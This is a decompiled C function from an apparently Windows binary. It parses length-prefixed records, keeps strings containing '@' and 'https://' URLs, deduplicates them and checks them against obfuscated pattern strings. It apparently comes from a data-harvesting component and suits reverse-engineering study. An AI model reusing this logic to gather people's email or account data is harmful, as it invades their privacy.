void __cdecl sub_1025E240(unsigned __int8 *a1, char a2, int a3, _DWORD *a4, int a5, int a6)
{
  _DWORD *v6; // eax
  _DWORD *v7; // esi
  unsigned __int8 v8; // al
  int v9; // edi
  unsigned __int8 *v10; // ebx
  unsigned __int8 v11; // al
  unsigned __int8 *v12; // ebx
  int v13; // edi
  int v14; // ebx
  _DWORD *v15; // eax
  _DWORD *v16; // esi
  int v17; // eax
  unsigned int v18; // ecx
  unsigned int *v19; // eax
  unsigned int v20; // esi
  void *v21; // eax
  void *v22; // edi
  size_t v23; // eax
  WCHAR *v24; // eax
  wchar_t *v25; // ebx
  _DWORD *v26; // esi
  _WORD *v27; // ecx
  wchar_t *v28; // edx
  __int16 v29; // ax
  wchar_t *v30; // eax
  void *v31; // edx
  void *v32; // ebx
  _WORD *v33; // ecx
  __int16 *v34; // edx
  __int16 v35; // ax
  _DWORD *v36; // edx
  int v37; // edi
  size_t v38; // esi
  void *v39; // eax
  _BYTE *v40; // edi
  WCHAR *v41; // esi
  WCHAR *v42; // ecx
  __int16 v43; // ax
  __int16 *v44; // ecx
  __int16 v45; // ax
  void *v46; // edx
  char *v47; // ecx
  __int16 v48; // ax
  void *v49; // edx
  char *v50; // ecx
  __int16 v51; // ax
  void *v52; // edx
  char *v53; // ecx
  __int16 v54; // ax
  wchar_t *v55; // ecx
  __int16 v56; // ax
  void *v57; // ebx
  const void *v58; // [esp-10h] [ebp-3Ch]
  unsigned __int64 v59; // [esp+4h] [ebp-28h] BYREF
  void *Block; // [esp+Ch] [ebp-20h]
  void *v61; // [esp+10h] [ebp-1Ch]
  int v62; // [esp+14h] [ebp-18h]
  int v63; // [esp+18h] [ebp-14h] BYREF
  wchar_t *String; // [esp+1Ch] [ebp-10h] BYREF
  wchar_t *Str; // [esp+20h] [ebp-Ch]
  _DWORD *v66; // [esp+24h] [ebp-8h]
  void *v67; // [esp+28h] [ebp-4h] BYREF
  unsigned __int8 *v68; // [esp+34h] [ebp+8h]
  unsigned __int8 *v69; // [esp+34h] [ebp+8h]

  v61 = nullptr;
  v6 = malloc(0x10u);
  v7 = v6;
  v66 = v6;
  if ( v6 == nullptr || sub_10235970(v6) == 0 )
    return;
  v8 = sub_1025E0B0(a1, &v59);
  v9 = v59;
  v10 = &a1[v8];
  v11 = sub_1025E0B0(v10, &v59);
  v12 = &v10[v11];
  v13 = v9 - v11;
  v68 = v12;
  if ( a2 == 13 )
  {
    v12 += (unsigned __int8)sub_1025E0B0(v12, &v59);
    v68 = v12;
  }
  if ( v13 > a3 )
    goto LABEL_100;
  if ( v13 > 0 )
  {
    do
    {
      v14 = (unsigned __int8)sub_1025E0B0(v12, &v59);
      v68 += v14;
      v15 = sub_1025DF70(v59);
      v16 = v15;
      if ( v15 == nullptr || *v15 == -1 )
      {
        v7 = v66;
        goto LABEL_100;
      }
      sub_102353C0((int)v66, (int)v15);
      v17 = v14 + *v16;
      v12 = v68;
      v13 -= v17;
    }
    while ( v13 > 0 );
    v7 = v66;
  }
  v18 = 0;
  HIDWORD(v59) = v12;
  v62 = 0;
  if ( v7[1] == 0 )
    goto LABEL_100;
  while ( 1 )
  {
    v19 = *(unsigned int **)(*v7 + 4 * v18);
    v20 = *v19;
    if ( *v19 != 0 )
      break;
LABEL_93:
    v7 = v66;
    v62 = ++v18;
    if ( v18 >= v66[1] )
      goto LABEL_97;
  }
  if ( v19[1] == 0 || v20 < 0xA )
  {
    v12 += v20;
    goto LABEL_93;
  }
  v21 = realloc(v61, v20 + 1);
  v22 = v21;
  if ( v21 != nullptr )
  {
    v61 = v21;
    v23 = **(_DWORD **)(*v66 + 4 * v62);
    if ( v20 < v23 )
      v23 = v20;
    memmove(v22, v12, v23);
    *((_BYTE *)v22 + v20) = 0;
    v69 = &v12[v20];
    v24 = sub_1023A870((LPCCH)v22);
    v25 = v24;
    Str = v24;
    if ( v24 == nullptr )
      goto LABEL_92;
    if ( a5 == 1 )
    {
      if ( sub_10256F10(v24) )
      {
        v26 = malloc(0x14u);
        if ( v26 != nullptr )
        {
          v27 = malloc(2 * wcslen(v25) + 2);
          *v26 = v27;
          if ( v27 != nullptr )
          {
            v28 = v25;
            do
            {
              v29 = *v28++;
              *v27++ = v29;
            }
            while ( v29 != 0 );
            v26[4] = 5;
            v26[1] = 0;
            v26[2] = 0;
            v26[3] = 0;
            sub_102353C0((int)a4, (int)v26);
          }
          else
          {
            free(v26);
          }
        }
      }
      goto LABEL_89;
    }
    if ( a5 == 0 )
    {
      v67 = nullptr;
      String = nullptr;
      sub_102567F0(v24, &String);
      if ( wcschr(v25, 0x40u) == nullptr )
        goto LABEL_87;
      if ( String != nullptr )
      {
        if ( sub_10235800(dword_10413768, (int)String, (int (__cdecl *)(_DWORD, int))wcscmp) == 0 )
        {
          v30 = _wcsdup(String);
          sub_102353C0((int)dword_10413768, (int)v30);
          if ( sub_10239830(L"Vh6wH6W964V5&$F&U[VU6Q'z sZ S+ 0FVU6Q'z sZ S+ 0F&U5Vh6wH6WT@l$aL$AP\"", v25, &v67) == -1 )
            goto LABEL_83;
          v31 = v67;
          if ( v67 != nullptr )
          {
            if ( wcslen((const unsigned __int16 *)v67) == 0 )
            {
LABEL_84:
              if ( v31 != nullptr )
              {
                memset(v31, 0, 2 * wcslen((const unsigned __int16 *)v31));
                free(v67);
                v67 = nullptr;
              }
              v25 = Str;
              goto LABEL_87;
            }
            v32 = malloc(0x14u);
            if ( v32 != nullptr )
            {
              v33 = malloc(2 * wcslen((const unsigned __int16 *)v67) + 2);
              *(_DWORD *)v32 = v33;
              if ( v33 == nullptr )
                goto LABEL_82;
              v34 = (__int16 *)v67;
              do
              {
                v35 = *v34++;
                *v33++ = v35;
              }
              while ( v35 != 0 );
              v36 = v66;
              *((_DWORD *)v32 + 4) = a6;
              *((_DWORD *)v32 + 1) = 0;
              *((_DWORD *)v32 + 2) = 0;
              *((_DWORD *)v32 + 3) = 0;
              v37 = HIDWORD(v59) + **(_DWORD **)*v36;
              if ( v36[1] <= 2u || (v38 = **(_DWORD **)(*v36 + 4)) == 0 )
              {
LABEL_64:
                if ( sub_10235800(a4, (int)v32, (int (__cdecl *)(_DWORD, int))sub_1025ACC0) == 0 )
                {
                  sub_102353C0((int)a4, (int)v32);
                  goto LABEL_83;
                }
                if ( *(_DWORD *)v32 != 0 )
                {
                  v44 = *(__int16 **)v32;
                  do
                    v45 = *v44++;
                  while ( v45 != 0 );
                  memset(*(void **)v32, 0, 2 * (((int)v44 - *(_DWORD *)v32 - 2) >> 1));
                  free(*(void **)v32);
                  *(_DWORD *)v32 = 0;
                }
                v46 = *((void **)v32 + 1);
                if ( v46 != nullptr )
                {
                  v47 = *((char **)v32 + 1);
                  do
                  {
                    v48 = *(_WORD *)v47;
                    v47 += 2;
                  }
                  while ( v48 != 0 );
                  memset(v46, 0, 2 * ((v47 - ((_BYTE *)v46 + 2)) >> 1));
                  free(*((void **)v32 + 1));
                  *((_DWORD *)v32 + 1) = 0;
                }
                v49 = *((void **)v32 + 2);
                if ( v49 != nullptr )
                {
                  v50 = *((char **)v32 + 2);
                  do
                  {
                    v51 = *(_WORD *)v50;
                    v50 += 2;
                  }
                  while ( v51 != 0 );
                  memset(v49, 0, 2 * ((v50 - ((_BYTE *)v49 + 2)) >> 1));
                  free(*((void **)v32 + 2));
                  *((_DWORD *)v32 + 2) = 0;
                }
                v52 = *((void **)v32 + 3);
                if ( v52 != nullptr )
                {
                  v53 = *((char **)v32 + 3);
                  do
                  {
                    v54 = *(_WORD *)v53;
                    v53 += 2;
                  }
                  while ( v54 != 0 );
                  memset(v52, 0, 2 * ((v53 - ((_BYTE *)v52 + 2)) >> 1));
                  free(*((void **)v32 + 3));
                  *((_DWORD *)v32 + 3) = 0;
                }
LABEL_82:
                free(v32);
                goto LABEL_83;
              }
              v39 = calloc(v38 + 1, 1u);
              Block = v39;
              if ( v37 != 0 && v39 != nullptr )
              {
                v58 = (const void *)v37;
                v40 = v39;
                memmove(v39, v58, v38);
                v40[v38] = 0;
              }
              else
              {
                v40 = Block;
                v41 = nullptr;
                if ( Block == nullptr )
                {
LABEL_46:
                  v63 = 0;
                  if ( v41 != nullptr
                    && wcslen(v41) != 0
                    && wcsstr(v41, L"https://") != nullptr
                    && sub_10239830(L"e}o}z!Q&G\"RG U5l$aL$A=$\"P\"G#Rz sZ SFVh6wH6WT0", v41, &v63) != -1
                    && v63 != 0 )
                  {
                    *((_DWORD *)v32 + 2) = v63;
                  }
                  if ( wcslen(Str) != 0
                    && *((_DWORD *)v32 + 2) == 0
                    && wcsstr(Str, L"https://") != nullptr
                    && sub_10239830(L"e}o}z!Q&G\"RG U5l$aL$A=$\"P\"G#Rz sZ SFVh6wH6WT0", Str, &v63) != -1
                    && v63 != 0 )
                  {
                    *((_DWORD *)v32 + 2) = v63;
                  }
                  if ( v40 != nullptr )
                  {
                    memset(v40, 0, strlen(v40));
                    free(v40);
                  }
                  if ( v41 != nullptr )
                  {
                    v42 = v41;
                    do
                      v43 = *v42++;
                    while ( v43 != 0 );
                    memset(v41, 0, 2 * (v42 - (v41 + 1)));
                    free(v41);
                  }
                  goto LABEL_64;
                }
              }
              v41 = nullptr;
              if ( strlen(v40) != 0 )
                v41 = sub_1023A870(v40);
              goto LABEL_46;
            }
LABEL_83:
            v31 = v67;
            goto LABEL_84;
          }
        }
LABEL_87:
        if ( String != nullptr )
        {
          memset(String, 0, 2 * wcslen(String));
          free(String);
        }
      }
    }
LABEL_89:
    v55 = v25;
    do
      v56 = *v55++;
    while ( v56 != 0 );
    memset(v25, 0, 2 * (v55 - (v25 + 1)));
    free(v25);
LABEL_92:
    v18 = v62;
    v12 = v69;
    goto LABEL_93;
  }
  v7 = v66;
LABEL_97:
  v57 = v61;
  if ( v61 != nullptr )
  {
    memset(v61, 0, strlen((const char *)v61));
    free(v57);
  }
LABEL_100:
  sub_10235710((int)v7, 1);
  free(v7);
}
